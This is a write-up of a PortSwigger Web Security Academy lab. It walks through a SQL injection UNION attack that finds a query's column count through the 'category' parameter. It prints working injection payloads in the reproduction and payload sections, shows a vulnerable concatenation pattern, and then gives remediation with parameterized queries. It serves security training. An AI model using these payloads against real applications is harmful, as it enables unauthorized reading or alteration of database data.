# SQL Injection UNION Attack — Determining the Number of Columns Returned by the Query

> PortSwigger Web Security Academy lab write-up. Educational purpose only.

![Lab](https://img.shields.io/badge/PortSwigger-Web%20Security%20Academy-orange)  
![Status](https://img.shields.io/badge/Status-Solved-success)  
![Category](https://img.shields.io/badge/Category-SQL%20Injection-blue)

---

## Lab Information

| Field | Value |
|---|---|
| Lab name | SQL injection UNION attack, determining the number of columns returned by the query |
| Platform | PortSwigger Web Security Academy |
| Category | SQL Injection |
| Difficulty | Apprentice |
| Status | Solved ✅ |
| Endpoint | `/filter?category=...` |
| Vulnerable parameter | `category` |

---

## Summary

The lab contained a SQL injection vulnerability in the `category` filter parameter.  
The goal was to determine how many columns were returned by the original SQL query so that a valid `UNION SELECT` statement could be constructed.

I confirmed that the original query returns **3 columns** by injecting a `UNION SELECT` statement with three `NULL` values.

---

## How the Vulnerability Works

A normal request looks like this:

```http
GET /filter?category=Pets
```

If the application concatenates user input directly into a SQL query, the backend may execute something similar to:

```sql
SELECT id, name, description
FROM products
WHERE category = 'Pets';
```

If the input is not handled safely, an attacker can modify the query by closing the string value:

```sql
WHERE category = 'Pets' UNION SELECT null,null,null-- -'
```

The `UNION SELECT` part adds a second result set, but it only works if it has the same number of columns as the original query.

---

## Reproduction Steps

### 1. Open the lab and inspect the category filter

Use any category, for example:

```text
/filter?category=Pets
```

### 2. Break out of the string context

Inject a single quote to see how the application handles it:

```text
Pets'
```

A database error can indicate that the input is being inserted into a SQL query.

### 3. Add a UNION SELECT statement

Because the original query has more than one column, start with one `NULL` and increase the number until no SQL error is returned:

```text
Pets' UNION SELECT NULL-- -
Pets' UNION SELECT NULL,NULL-- -
Pets' UNION SELECT NULL,NULL,NULL-- -
```

### 4. Confirm the correct column count

The payload that completed the lab was:

```text
Pets' UNION SELECT null,null,null-- -
```

URL-encoded version:

```text
/filter?category=Pets%27+UNION+SELECT+null,null,null--%20
```

Explanation of encoding:

- `%27` = `'`
- `+` or `%20` = space
- `-- -` comments out the rest of the original query

---

## Payloads Used

```text
Pets'
Pets' UNION SELECT NULL-- -
Pets' UNION SELECT NULL,NULL-- -
Pets' UNION SELECT NULL,NULL,NULL-- -
```

Final working payload:

```text
Pets' UNION SELECT null,null,null-- -
```

---

## Proof of Concept

### Initial attempt: missing string breakout / incorrect structure

This first attempt did not solve the lab because the payload was not properly breaking out of the original SQL string context:

![Initial payload attempt](images/01-initial-payload-not-solved.png)

### Successful payload

After using `%27` for the single quote, `+` for spaces, and `--%20` to comment the remaining SQL, the lab was solved:

![Solved lab](images/02-solved.png)

---

## Why `NULL` Is Used

`NULL` is a good placeholder for column-count testing because it is compatible with many SQL data types.  
Instead of guessing whether a column contains text, numbers, or dates, `NULL` can be used while checking the column count.

The `UNION` operator has an important rule:

> The number of columns in the injected query must match the number of columns in the original query.

That is why this works:

```sql
UNION SELECT null,null,null
```

when the original query returns 3 columns.

---

## Root Cause

The application builds the SQL query by concatenating user-controlled input directly into the query string without using parameterized queries or prepared statements.

Example of vulnerable code pattern:

```python
query = "SELECT * FROM products WHERE category = '" + category + "'"
```

This allows the attacker to change the meaning of the query by injecting quotes, SQL keywords, comments, and additional statements.

---

## Impact

If this issue existed in a real application, an attacker might be able to:

- Read unauthorized data from the database
- Extract sensitive records from other tables
- Bypass authentication in some cases
- Modify or delete data if the database user has write privileges
- Potentially execute operating system commands in severe misconfigured environments

---

## Remediation

The main fix is to use parameterized queries / prepared statements.

Secure example:

```python
cursor.execute(
    "SELECT * FROM products WHERE category = ?",
    (category,)
)
```

Additional defenses:

- Never concatenate user input into SQL queries
- Apply least privilege to database accounts
- Use input validation as an extra layer, not as the main defense
- Use a WAF/IDS only as a secondary protection
- Monitor for common SQL injection patterns in logs

---

## Lessons Learned

- Always determine the injection context first: string, number, or query parameter
- A single quote can help identify string-based injection
- `UNION SELECT` requires the same column count as the original query
- `NULL` is useful for testing column count without knowing data types
- URL encoding matters when testing through the browser address bar

---

## References

- PortSwigger Web Security Academy — SQL Injection
- PortSwigger — SQL injection UNION attacks
- OWASP — SQL Injection
- OWASP — SQL Injection Prevention Cheat Sheet

---

## Disclaimer

This write-up is for educational purposes only. It documents an authorized practice lab from PortSwigger Web Security Academy. Do not test systems without explicit permission.
